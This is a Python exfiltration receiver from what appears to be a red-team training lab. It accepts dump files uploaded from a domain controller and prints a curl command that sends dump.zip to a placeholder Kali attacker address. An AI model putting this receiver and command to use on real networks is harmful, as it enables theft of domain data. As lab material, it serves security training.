#!/usr/bin/env python3
"""
5단계 — 유출 수신 서버 (Kali, A5-04 대응)

SKY-DC01 에서 curl POST로 전송하는 덤프 파일을 수신한다.
사용법: python3 01-exfil-receiver.py [--port 8080]

수신 파일은 실습 종료 후 삭제한다 (S-07).
"""

import http.server
import os
import sys
import argparse
import hashlib
from datetime import datetime, timezone


UPLOAD_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "received")


class UploadHandler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        if content_length == 0:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"Empty request")
            return

        os.makedirs(UPLOAD_DIR, exist_ok=True)
        timestamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
        filename = f"exfil-{timestamp}.bin"
        filepath = os.path.join(UPLOAD_DIR, filename)

        body = self.rfile.read(content_length)
        with open(filepath, "wb") as f:
            f.write(body)

        sha256 = hashlib.sha256(body).hexdigest()
        size_kb = len(body) / 1024

        print(f"[+] 수신: {filename}  ({size_kb:.1f} KB)")
        print(f"    SHA-256: {sha256}")
        print(f"    출발지: {self.client_address[0]}:{self.client_address[1]}")

        self.send_response(200)
        self.end_headers()
        self.wfile.write(f"OK {sha256}\n".encode())

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"SkyLogis Exfil Receiver - Lab Only\n")

    def log_message(self, format, *args):
        # 기본 로그 출력
        sys.stderr.write(f"[{datetime.now(timezone.utc).isoformat()}] {args[0]}\n")


def main():
    parser = argparse.ArgumentParser(description="유출 수신 서버 (Kali)")
    parser.add_argument("--port", type=int, default=8080, help="수신 포트 (기본 8080)")
    parser.add_argument("--bind", default="0.0.0.0", help="바인드 주소")
    args = parser.parse_args()

    print("=" * 60)
    print(f" 5단계: 유출 수신 서버")
    print(f" 대기: {args.bind}:{args.port}")
    print(f" 저장: {UPLOAD_DIR}")
    print("=" * 60)
    print()
    print(" DC에서 전송:")
    print(f'   curl -X POST -F "file=@dump.zip" http://<Kali_IP>:{args.port}/upload')
    print()

    server = http.server.HTTPServer((args.bind, args.port), UploadHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] 종료.")
        server.shutdown()


if __name__ == "__main__":
    main()
